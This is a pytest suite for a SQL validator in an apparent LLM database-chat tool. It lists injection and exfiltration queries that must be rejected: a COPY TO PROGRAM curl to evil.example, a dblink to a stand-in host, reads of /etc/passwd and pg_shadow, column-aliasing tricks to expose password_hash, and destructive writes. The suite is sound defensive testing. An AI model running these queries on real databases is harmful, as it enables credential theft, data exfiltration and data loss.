"""Attack tests. `password_hash`, `employees` and system tables must stay out of reach."""

import pytest

from dbchat.security.sql_validator import QueryRejected, validate_sql
from tests.conftest import make_table

# What an analyst sees: no employees table, no customers.password_hash.
VISIBLE = [
    make_table("customers", "id", "name", "email", "country", "created_at"),
    make_table("orders", "id", "customer_id", "status", "ordered_at"),
    make_table("order_items", "order_id", "product_id", "quantity", "unit_price"),
    make_table("products", "id", "name", "category", "price", "stock"),
    make_table("Mixed", "Id", schema="public"),
]


def check(sql):
    return validate_sql(sql, VISIBLE, "public")


ATTACKS = {
    "writes": [
        "DELETE FROM orders",
        "UPDATE orders SET status = 'x'",
        "INSERT INTO orders VALUES (1)",
        "MERGE INTO orders o USING orders s ON o.id = s.id WHEN MATCHED THEN DELETE",
        "TRUNCATE orders",
        "DROP TABLE orders",
        "CREATE TABLE t AS SELECT 1",
        "ALTER TABLE orders ADD x int",
        "GRANT ALL ON orders TO public",
        "SELECT id INTO stolen FROM orders",
        "WITH d AS (DELETE FROM orders RETURNING id) SELECT * FROM d",
        "WITH d AS (UPDATE orders SET status = 'x' RETURNING id) SELECT * FROM d",
        "WITH d AS (INSERT INTO orders VALUES (1) RETURNING id) SELECT * FROM d",
        "SELECT id FROM orders FOR UPDATE",
        "SELECT id FROM orders FOR SHARE",
    ],
    "other statements": [
        "",
        ";",
        "-- nothing",
        "COPY orders TO PROGRAM 'curl evil.example'",
        "COPY (SELECT 1) TO '/tmp/x'",
        "SET default_transaction_read_only = off",
        "SET ROLE postgres",
        "SHOW ALL",
        "EXPLAIN ANALYZE SELECT 1",
        "CALL p()",
        "DO $$ BEGIN END $$",
        "VACUUM",
        "BEGIN",
        "COMMIT",
        "LISTEN x",
        "PREPARE p AS SELECT 1",
        "EXECUTE p",
        "DECLARE c CURSOR FOR SELECT 1",
    ],
    "several statements": [
        "SELECT 1; SELECT 2",
        "SELECT 1; DROP TABLE orders",
        "SELECT 1; COMMIT; DROP TABLE orders",
        "SELECT 1 /* ; */; DELETE FROM orders --",
    ],
    "tables": [
        "SELECT * FROM employees",
        "SELECT * FROM public.employees",
        'SELECT * FROM "employees"',
        "SELECT * FROM EMPLOYEES",
        "TABLE employees",
        "SELECT * FROM ONLY employees",
        "SELECT * FROM orders, employees",
        "SELECT * FROM orders o JOIN employees e ON e.id = o.id",
        "SELECT (SELECT max(salary) FROM employees)",
        "SELECT id FROM orders WHERE id IN (SELECT id FROM employees)",
        "SELECT id FROM orders WHERE EXISTS (SELECT 1 FROM employees WHERE salary > 1)",
        "SELECT id FROM orders UNION SELECT id FROM employees",
        "SELECT id FROM orders ORDER BY (SELECT max(salary) FROM employees)",
        "WITH e AS (SELECT * FROM employees) SELECT * FROM e",
        "SELECT * FROM (SELECT * FROM (SELECT * FROM employees) a) b",
        "SELECT o.id FROM orders o, LATERAL (SELECT * FROM employees) e",
        "SELECT * FROM shop.public.employees",
        "SELECT * FROM shop.public.orders",
        "SELECT * FROM other.orders",
        "SELECT * FROM mixed",
        # The CTE name must not open the real table outside the CTE's scope.
        "WITH employees AS (SELECT * FROM employees) SELECT * FROM employees",
        "WITH employees AS (SELECT 1 AS id) SELECT * FROM public.employees",
        "SELECT * FROM (WITH employees AS (SELECT 1 AS id) SELECT * FROM employees) x, employees",
        "SELECT * FROM employees, (WITH employees AS (SELECT 1 AS id) SELECT * FROM employees) x",
    ],
    "system catalog": [
        "SELECT * FROM pg_shadow",
        "SELECT * FROM pg_catalog.pg_authid",
        "SELECT * FROM pg_stat_activity",
        "SELECT * FROM information_schema.tables",
        "SELECT 'employees'::regclass",
        "SELECT CAST('postgres' AS regrole)",
        "SELECT ctid FROM orders",
        "SELECT tableoid FROM orders",
        "SELECT o.xmin FROM orders o",
        "SELECT current_user",
        "SELECT session_user",
        "SELECT version()",
        "SELECT current_setting('data_directory')",
    ],
    "hidden columns": [
        "SELECT password_hash FROM customers",
        "SELECT c.password_hash FROM customers c",
        "SELECT PASSWORD_HASH FROM customers",
        'SELECT "password_hash" FROM customers',
        "SELECT upper(password_hash) AS name FROM customers",
        "SELECT name FROM customers WHERE password_hash LIKE 'a%'",
        "SELECT name FROM customers ORDER BY password_hash",
        "SELECT count(*) FROM customers GROUP BY password_hash",
        "SELECT count(*) FROM customers HAVING max(password_hash) > 'a'",
        "SELECT count(*) FILTER (WHERE password_hash > 'a') FROM customers",
        "SELECT rank() OVER (ORDER BY password_hash) FROM customers",
        "SELECT CASE WHEN password_hash > 'a' THEN 1 END FROM customers",
        "SELECT x.password_hash FROM (SELECT * FROM customers) x",
        "WITH x AS (SELECT * FROM customers) SELECT password_hash FROM x",
        "SELECT 1 FROM customers a JOIN customers b USING (password_hash)",
        "SELECT 1 FROM customers a JOIN customers b ON a.password_hash = b.password_hash",
        "SELECT 1 FROM customers a NATURAL JOIN customers b",
        "SELECT z.* FROM customers c, LATERAL (SELECT c.password_hash) z",
        "SELECT o.id FROM orders o WHERE EXISTS (SELECT 1 FROM customers WHERE password_hash > 'a')",
        "SELECT p FROM customers AS c(a, b, d, p)",
        "SELECT c.p FROM customers AS c(a, b, d, p)",
        # Column 4 of the real table is password_hash, renamed here to a visible name.
        "SELECT c.id FROM customers AS c(x, y, z, id)",
        "SELECT id FROM customers c(x, y, z, id)",
        "SELECT j.id FROM (customers c CROSS JOIN orders o) AS j(a, b, c, id)",
        "SELECT j.* FROM (customers c CROSS JOIN orders o) AS j",
    ],
    "whole rows": [
        "SELECT c FROM customers c",
        "SELECT customers FROM customers",
        "SELECT c::text FROM customers c",
        "SELECT (c).password_hash FROM customers c",
        "SELECT (c).* FROM customers c",
        "SELECT (c.*)::text FROM customers c",
        "SELECT row_to_json(c) FROM customers c",
        "SELECT to_jsonb(c) FROM customers c",
        "SELECT json_agg(c) FROM customers c",
        "SELECT array_agg(c) FROM customers c",
        "SELECT string_agg(c::text, ',') FROM customers c",
        "SELECT concat(c) FROM customers c",
        "SELECT concat(c.*) FROM customers c",
        "SELECT count(DISTINCT c) FROM customers c",
        "SELECT max(c::text) FROM customers c",
        "SELECT name FROM customers c WHERE c::text LIKE '%a%'",
        "SELECT name FROM customers c ORDER BY c",
        "SELECT name AS c FROM customers c ORDER BY c::text",
        "SELECT c.row_to_json FROM customers c",
        "SELECT (SELECT c) FROM customers c",
        "SELECT x FROM customers c, LATERAL (SELECT c) AS y(x)",
    ],
    "functions": [
        "SELECT pg_sleep(60)",
        "SELECT PG_SLEEP(60)",
        'SELECT "pg_sleep"(60)',
        "SELECT pg_catalog.pg_sleep(60)",
        "SELECT * FROM pg_sleep(60)",
        "SELECT id FROM orders WHERE pg_sleep(1) IS NULL",
        "SELECT id FROM orders ORDER BY pg_sleep(1)",
        "SELECT pg_read_file('/etc/passwd')",
        "SELECT * FROM pg_ls_dir('/')",
        "SELECT lo_import('/etc/passwd')",
        "SELECT lo_export(1, '/tmp/x')",
        "SELECT * FROM dblink('host=evil.example', 'SELECT 1') AS t(a int)",
        "SELECT query_to_xml('SELECT * FROM employees', true, true, '')",
        "SELECT table_to_xml('employees', true, true, '')",
        "SELECT set_config('statement_timeout', '0', false)",
        "SELECT set_config('transaction_read_only', 'off', true)",
        "SELECT nextval('s')",
        "SELECT pg_terminate_backend(1)",
        "SELECT pg_advisory_lock(1)",
        "SELECT pg_notify('a', 'b')",
        "SELECT repeat('x', 1000000000)",
        "SELECT public.lower('x')",
        "SELECT my_function(1)",
        "SELECT 1 OPERATOR(pg_catalog.+) 2",
    ],
    "other": [
        "SELECT $1",
        "SELECT :name",
        "SELECT %s",
        "WITH RECURSIVE r AS (SELECT 1 AS n UNION ALL SELECT n + 1 FROM r) SELECT n FROM r",
        "SELECT " + "(" * 3000 + "1" + ")" * 3000,
        "SELECT '" + "a" * 20_000 + "'",
        "SELECT 'a\x00b'",
        "not sql at all",
    ],
}


@pytest.mark.parametrize(
    "sql", [pytest.param(s, id=f"{group}: {s[:60]!r}") for group, items in ATTACKS.items() for s in items]
)  # fmt: skip
def test_attack_is_rejected(sql):
    with pytest.raises(QueryRejected):
        check(sql)


ALLOWED = [
    "SELECT * FROM orders",
    "SELECT count(*) FROM customers;",
    "SELECT o.* FROM orders o LIMIT 5",
    "SELECT ID, Status FROM Public.Orders",
    'SELECT "Id" FROM "Mixed"',
    "SELECT country, count(*) AS n FROM customers GROUP BY country HAVING count(*) > 1 ORDER BY n DESC",
    "SELECT country, count(*) FROM customers GROUP BY 1 ORDER BY 2 DESC, 1",
    "SELECT date_trunc('month', ordered_at) AS m, count(*) FROM orders GROUP BY m ORDER BY m",
    "SELECT to_char(ordered_at, 'YYYY-MM') AS m, count(*) FROM orders GROUP BY 1 ORDER BY 1",
    "SELECT id FROM orders WHERE ordered_at >= date '2025-02-01' - interval '7 days'",
    "SELECT id FROM orders WHERE ordered_at > now() - interval '1 year' OR ordered_at::date = current_date",
    "SELECT extract(year FROM ordered_at) AS y, date_part('month', ordered_at) FROM orders",
    "SELECT name FROM products WHERE name ILIKE '%lamp%' AND category IN ('Lighting', 'Office')",
    "SELECT name FROM products WHERE name ~* '^la' AND price BETWEEN 1 AND 100 AND stock IS NOT NULL",
    "SELECT sum(quantity * unit_price)::numeric(12, 2), round(avg(unit_price), 2) FROM order_items",
    "SELECT coalesce(max(price), 0), nullif(min(stock), 0) FROM products",
    "SELECT count(*) FILTER (WHERE status = 'shipped') * 100.0 / count(*) FROM orders",
    "SELECT CASE WHEN stock = 0 THEN 'out' ELSE 'in' END AS s, count(*) FROM products GROUP BY s",
    "SELECT c.name, o.id FROM customers c LEFT JOIN orders o ON o.customer_id = c.id WHERE o.id IS NULL",
    "SELECT order_id FROM order_items a JOIN order_items b USING (order_id)",
    "SELECT name FROM customers c WHERE NOT EXISTS (SELECT 1 FROM orders o WHERE o.customer_id = c.id)",
    "SELECT name FROM products WHERE price > (SELECT avg(price) FROM products)",
    "WITH t AS (SELECT customer_id, count(*) AS n FROM orders GROUP BY 1) SELECT max(n) FROM t",
    "WITH orders AS (SELECT id FROM orders) SELECT * FROM orders",
    "WITH employees AS (SELECT 1 AS id) SELECT * FROM employees",
    "WITH t(a) AS (SELECT id FROM orders) SELECT a FROM t",
    "SELECT x.a, v.b FROM (SELECT id FROM orders) AS x(a), (VALUES (1)) AS v(b)",
    "SELECT id, row_number() OVER (PARTITION BY status ORDER BY ordered_at DESC) AS r FROM orders",
    "SELECT id, lag(id) OVER (ORDER BY id), sum(id) OVER (ORDER BY id ROWS BETWEEN 2 PRECEDING AND CURRENT ROW) FROM orders",
    "SELECT percentile_cont(0.5) WITHIN GROUP (ORDER BY price) FROM products",
    "SELECT DISTINCT ON (customer_id) customer_id, id FROM orders ORDER BY customer_id, ordered_at DESC",
    "SELECT string_agg(name, ', ' ORDER BY name) FROM products",
    "SELECT id FROM orders UNION ALL SELECT id FROM products ORDER BY id LIMIT 3 OFFSET 1",
    "SELECT o.id, x.n FROM orders o CROSS JOIN LATERAL (SELECT count(*) AS n FROM order_items i WHERE i.order_id = o.id) x",
    "SELECT d::date FROM generate_series(date '2025-01-01', date '2025-01-05', interval '1 day') AS d",
    "SELECT lower(name) || '-' || length(name), 'DROP TABLE x; --' FROM customers -- comment",
    "SELECT 100 % 7, name FROM customers WHERE name LIKE 'C%'",
]  # fmt: skip


@pytest.mark.parametrize("sql", ALLOWED)
def test_normal_query_is_allowed(sql):
    check(sql)


def test_star_expands_to_visible_columns_only():
    for sql in ("SELECT * FROM customers", "SELECT c.* FROM customers c"):
        result = check(sql)
        assert '"email"' in result
        assert "password_hash" not in result
        assert "*" not in result


def test_comments_do_not_reach_the_database():
    assert "secret" not in check("SELECT 1 /* secret */ -- secret")


def test_message_is_the_same_for_forbidden_and_missing_tables():
    def message(table):
        with pytest.raises(QueryRejected) as error:
            check(f"SELECT 1 FROM {table}")
        return str(error.value).replace(table, "?")

    assert message("employees") == message("does_not_exist")


@pytest.mark.integration
@pytest.mark.parametrize("sql", [sql for sql in ALLOWED if "Mixed" not in sql])
def test_rewritten_query_gives_the_same_rows(sql, shop):
    """The generated SQL must mean the same as what the LLM wrote."""
    original = shop.execute(sql.rstrip(";"))
    rewritten = shop.execute(check(sql))
    if "SELECT *" in sql or ".*" in sql:
        assert rewritten.columns == original.columns
    assert sorted(map(repr, rewritten.rows)) == sorted(map(repr, original.rows))
